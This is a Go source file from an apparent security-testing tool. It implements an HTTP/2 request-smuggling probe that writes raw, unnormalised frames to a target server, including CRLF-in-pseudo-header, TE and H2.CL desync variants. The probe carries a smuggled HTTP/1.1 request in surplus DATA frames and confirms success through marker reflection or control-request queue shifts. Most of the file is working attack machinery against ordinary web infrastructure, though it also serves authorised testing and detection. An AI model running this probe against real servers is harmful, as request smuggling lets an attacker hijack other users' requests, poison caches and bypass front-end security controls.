package probe

import (
	"context"
	"errors"
	"fmt"
	"net"
	"strings"
	"time"

	"golang.org/x/net/http2"
	"golang.org/x/net/http2/hpack"

	"github.com/skyrimdlyalohov-droid/omnislash/obfuscation"
)

// H2BinarySmuggleProbe writes the socket-free binary generator's exact frames to
// an already dialed HTTP/2 connection. No HTTP library gets to normalise the
// HEADERS block, so CRLF-in-pseudo-header and lowercase TE bytes reach the
// wire unchanged.
type H2BinarySmuggleProbe struct {
	// Modes selects generator families; empty runs all three.
	Modes []string
	// Authority defaults to the target host. Path defaults to the target path.
	Authority string
	Path      string
	Scheme    string
	// DeclaredLength is the H2.CL value. Zero is the classic desync form.
	DeclaredLength int
	// SmuggledBody is the verbatim HTTP/1.1 request carried in surplus DATA.
	SmuggledBody string
	// PseudoTarget is "path" (default) or "authority" for pseudo-CRLF mode.
	PseudoTarget string
	Tag          string
	// OOB injects OMNI_OOB_HOST collision headers into the smuggled HTTP/1.1
	// request. No connection to the collision domain is made.
	OOB bool
	// SuccessContains upgrades the probe from evidence-only to a confirmed finding.
	SuccessContains string

	Attempts   int
	Timeout    time.Duration
	Idle       time.Duration
	MaxBody    int64
	AllowPlain bool // test-only override for net.Pipe conns
}

func (p *H2BinarySmuggleProbe) Name() string { return "h2-binary-smuggle" }

func (p *H2BinarySmuggleProbe) Execute(ctx context.Context, target Target, conn net.Conn) (*Result, error) {
	return nil, fmt.Errorf("%w: use ExecuteMulti", ErrMultiConn)
}

func (p *H2BinarySmuggleProbe) modes() []obfuscation.H2SmuggleMode {
	all := obfuscation.H2SmuggleModes()
	if len(p.Modes) == 0 {
		return all
	}
	out := make([]obfuscation.H2SmuggleMode, 0, len(p.Modes))
	for _, raw := range p.Modes {
		for _, mode := range all {
			if string(mode) == strings.ToLower(strings.TrimSpace(raw)) {
				out = append(out, mode)
				break
			}
		}
	}
	return out
}

// controlResponse sends one clean H2 GET on a fresh connection. It gives the
// probe its own baseline and post-smuggle observation, so a 400 Bad Request or
// PROTOCOL_ERROR alone can never be mistaken for a queue shift. The control
// exchange is intentionally not part of the audited Result: RawPair must stay
// byte-identical to the smuggling write.
func (p *H2BinarySmuggleProbe) controlResponse(ctx context.Context, run *ExchangeRun, target Target, authority, path string, idle time.Duration, maxBody int64) (int, []byte, error) {
	dialMode := DialPlain
	if !p.AllowPlain {
		dialMode = DialH2Rotate
	}
	var (
		status  int
		body    []byte
		readErr error
	)
	err := run.Do(dialMode, func(conn net.Conn) error {
		ce := newExec(ctx, p.Name()+"/control", target, conn, p.Timeout, defaultMaxHeader, maxBody)
		tunnel, err := newH2Tunnel(ce, authority, maxBody)
		if err != nil {
			return err
		}
		resp, err := tunnel.do(ctx, "GET", path, idle)
		if resp == nil {
			if err != nil {
				return err
			}
			return errors.New("probe: h2 control got no response")
		}
		status = resp.status
		body = append([]byte(nil), resp.body...)
		readErr = err
		return nil
	})
	if err != nil {
		return 0, nil, err
	}
	return status, body, readErr
}

// rejectedParserResponse reports the ordinary parser refusals we observe from
// a balanced front-end. They are evidence that the frame was rejected, not
// that a back-end queue was shifted.
func rejectedParserResponse(status int, readErr error) bool {
	if status == 400 || status == 405 {
		return true
	}
	if readErr == nil {
		return false
	}
	upper := strings.ToUpper(readErr.Error())
	return strings.Contains(upper, "PROTOCOL_ERROR") || strings.Contains(upper, "RST_STREAM")
}

func (p *H2BinarySmuggleProbe) ExecuteMulti(ctx context.Context, target Target, source ConnSource) (*Result, error) {
	if source == nil || target.Addr == "" {
		return nil, fmt.Errorf("probe: h2-binary-smuggle needs a target and conn source")
	}
	modes := p.modes()
	if len(modes) == 0 {
		return nil, errors.New("probe: h2-binary-smuggle has no valid mode")
	}
	attempts := p.Attempts
	if attempts <= 0 {
		attempts = 1
	}
	idle := orDuration(p.Idle, time.Second)
	maxBody := orInt64(p.MaxBody, defaultMaxBody)
	authority := p.Authority
	if authority == "" {
		authority = target.HostHeader()
	}
	path := p.Path
	if path == "" {
		path = target.RequestPath()
	}
	scheme := p.Scheme
	if scheme == "" {
		scheme = "https"
	}

	dialMode := DialPlain
	if !p.AllowPlain {
		dialMode = DialH2Rotate
	}
	run := (&Runner{}).Exchange(ctx, target, source, p.Name(), p.Timeout, defaultMaxHeader, maxBody)
	defer run.Close()

	baseStatus, _, baseErr := p.controlResponse(ctx, run, target, authority, path, idle, maxBody)

	var e *exec
	first := true
	dialMain := func() error {
		if first {
			if err := run.OpenMode(dialMode); err != nil {
				return err
			}
			e = run.Exec()
			first = false
			return nil
		}
		return run.ReconnectMode(dialMode)
	}

	// This probe owns its parser verdict. The generic response-body FSM is not
	// allowed to turn a plain 400 into desync_confirmed after Run returns.
	finalize := func(state ParserState) *Result {
		e.res.ParserVerdictOwned = true
		e.res.ParserDivergence = string(state)
		return e.finish()
	}

	confirmed := false
	rejected := false

	for _, mode := range modes {
		for attempt := 1; attempt <= attempts; attempt++ {
			if err := ctx.Err(); err != nil {
				if e == nil {
					return nil, err
				}
				return finalize(ParserEngineFault), err
			}
			if err := dialMain(); err != nil {
				if e == nil {
					return nil, fmt.Errorf("probe: dial for %s: %w", mode, err)
				}
				if hasValidHTTPResponse(e.res) && isProxyTransportCause(err) {
					addFindingOnce(e.res, Finding{Kind: "transport_retry", Confidence: ConfidenceLow, Detail: "Transport Retry: proxy transport failure; target response already observed"})
					state := ParserSyncOK
					if confirmed {
						state = ParserFEClosedBEWaiting
					} else if rejected {
						state = ParserTargetRejected
					}
					return finalize(state), nil
				}
				return finalize(ParserEngineFault), fmt.Errorf("probe: dial for %s (attempt %d): %w", mode, attempt, err)
			}
			conn := run.Conn()

			smuggled := []byte(p.SmuggledBody)
			if p.OOB {
				domain := OOBDomain(path+"/"+string(mode), p.Tag, "")
				if domain != "" {
					smuggled = AppendOOBToSmuggled(smuggled, domain)
				}
			}
			stream, err := obfuscation.BuildH2BinarySmuggle(mode, obfuscation.H2BinaryOptions{
				Method:         "POST",
				Path:           path,
				Authority:      authority,
				Scheme:         scheme,
				DeclaredLength: p.DeclaredLength,
				Smuggled:       smuggled,
				PseudoTarget:   p.PseudoTarget,
				Tag:            p.Tag,
			})
			if err != nil {
				return finalize(ParserEngineFault), fmt.Errorf("probe: build %s: %w", mode, err)
			}
			if err := e.write(stream); err != nil {
				return finalize(ParserEngineFault), fmt.Errorf("probe: write %s: %w", mode, err)
			}
			e.res.RawPair = &RawPair{Clean: "", Mutated: string(stream), Minimal: string(stream), Mutation: string(mode)}

			fr := http2.NewFramer(conn, conn)
			fr.ReadMetaHeaders = hpack.NewDecoder(4096, nil)
			tunnel := &h2Tunnel{e: e, fr: fr, nextID: 3, maxBody: maxBody, host: authority}
			resp, readErr := tunnel.readStream(ctx, 1, idle)
			if readErr != nil && !isTimeout(readErr) {
				e.addFinding(Finding{Kind: "h2_binary_stream_error", Confidence: ConfidenceLow,
					Detail: fmt.Sprintf("%s attempt %d: %v", mode, attempt, readErr)})
			}
			if rejectedParserResponse(0, readErr) {
				rejected = true
			}
			if resp != nil {
				e.res.Responses = append(e.res.Responses, resp.response(len(e.res.Responses)+1))
				if rejectedParserResponse(resp.status, nil) {
					rejected = true
				}
				if p.SuccessContains != "" && containsMarker(resp.body, p.SuccessContains) {
					e.addFinding(Finding{Kind: "h2_binary_smuggle_confirmed", Confidence: ConfidenceHigh,
						Detail:   fmt.Sprintf("%s delivered marker %q to stream 1 on attempt %d", mode, p.SuccessContains, attempt),
						Response: len(e.res.Responses)})
					confirmed = true
					run.Close()
					return finalize(ParserFEClosedBEWaiting), nil
				}
			}

			// A rejection is only a rejection if a fresh control request still
			// lands where it did before the binary write.
			if !confirmed && baseErr == nil {
				status, body, controlErr := p.controlResponse(ctx, run, target, authority, path, idle, maxBody)
				if controlErr == nil {
					marker := p.SuccessContains != "" && containsMarker(body, p.SuccessContains)
					if status != baseStatus || marker {
						detail := fmt.Sprintf("control GET %s status %d -> %d", path, baseStatus, status)
						if marker {
							detail += "; smuggled marker delivered to control stream"
						}
						addFindingOnce(e.res, Finding{Kind: "h2_control_queue_shift", Confidence: ConfidenceHigh,
							Detail: detail})
						confirmed = true
						run.Close()
						return finalize(ParserFEClosedBEWaiting), nil
					}
				} else if rejectedParserResponse(0, controlErr) {
					rejected = true
				}
			}

			run.Close()
		}
	}
	if baseErr != nil {
		addFindingOnce(e.res, Finding{Kind: "h2_control_baseline_error", Confidence: ConfidenceLow,
			Detail: baseErr.Error()})
	}
	if rejected {
		addFindingOnce(e.res, Finding{Kind: "h2_binary_rejected", Confidence: ConfidenceLow,
			Detail: "ordinary 400/405 or PROTOCOL_ERROR; parser rejection, not desync"})
	}
	e.addFinding(Finding{Kind: "h2_binary_smuggle_sent", Confidence: ConfidenceLow,
		Detail: fmt.Sprintf("raw frames sent for %d modes; no success marker or control shift", len(modes))})
	state := ParserSyncOK
	if confirmed {
		state = ParserFEClosedBEWaiting
	} else if rejected {
		state = ParserTargetRejected
	}
	return finalize(state), nil
}

var _ Probe = (*H2BinarySmuggleProbe)(nil)
var _ MultiConnProbe = (*H2BinarySmuggleProbe)(nil)
